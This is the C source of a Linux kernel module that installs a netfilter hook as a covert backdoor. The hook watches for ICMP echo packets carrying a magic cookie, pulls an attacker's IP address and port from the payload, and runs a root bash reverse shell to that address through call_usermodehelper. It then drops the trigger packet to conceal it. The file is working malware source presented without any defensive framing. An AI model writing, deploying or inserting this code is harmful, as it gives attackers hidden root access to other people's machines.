#include <linux/module.h>
#include <linux/netfilter.h>
#include <linux/netfilter_ipv4.h>
#include <linux/ip.h>
#include <linux/icmp.h>
#include <linux/kmod.h>

#include "magic_packet.h"

#define MAGIC_SIZE 8
static const u8 magic_cookie[MAGIC_SIZE] = {
	0xde, 0xad, 0xbe, 0xef, 0xca, 0xfe, 0xba, 0xbe
};

static struct nf_hook_ops nf_ops;

static unsigned int magic_fn(void *priv, struct sk_buff *skb,
	const struct nf_hook_state *state)
{
	struct iphdr *iph;
	struct icmphdr *icmph;
	unsigned int iphlen;
	u8 *data;
	char ip_str[16];
	u16 rport;
	char cmd[96];
	char *argv[] = { "/bin/bash", "-c", cmd, NULL };
	char *envp[] = {
		"HOME=/root",
		"PATH=/usr/sbin:/usr/bin:/sbin:/bin",
		NULL
	};

	if (!skb)
		return NF_ACCEPT;
	if (!pskb_may_pull(skb, sizeof(struct iphdr)))
		return NF_ACCEPT;

	iph = ip_hdr(skb);
	if (iph->protocol != IPPROTO_ICMP)
		return NF_ACCEPT;

	iphlen = iph->ihl * 4;
	if (!pskb_may_pull(skb, iphlen + sizeof(struct icmphdr) + MAGIC_SIZE + 6))
		return NF_ACCEPT;

	iph = ip_hdr(skb);
	icmph = (struct icmphdr *)((u8 *)iph + iphlen);
	if (icmph->type != ICMP_ECHO || icmph->code != 0)
		return NF_ACCEPT;

	data = (u8 *)(icmph + 1);
	if (memcmp(data, magic_cookie, MAGIC_SIZE) != 0)
		return NF_ACCEPT;

	snprintf(ip_str, sizeof(ip_str), "%u.%u.%u.%u",
		data[8], data[9], data[10], data[11]);
	rport = ((u16)data[12] << 8) | data[13];

	snprintf(cmd, sizeof(cmd), "bash -i >& /dev/tcp/%s/%u 0>&1", ip_str, rport);
	call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
	return NF_DROP;
}

int magic_init(void)
{
	nf_ops.hook = magic_fn;
	nf_ops.pf = PF_INET;
	nf_ops.hooknum = NF_INET_PRE_ROUTING;
	nf_ops.priority = NF_IP_PRI_FIRST;
	return nf_register_net_hook(&init_net, &nf_ops);
}

void magic_exit(void)
{
	nf_unregister_net_hook(&init_net, &nf_ops);
}
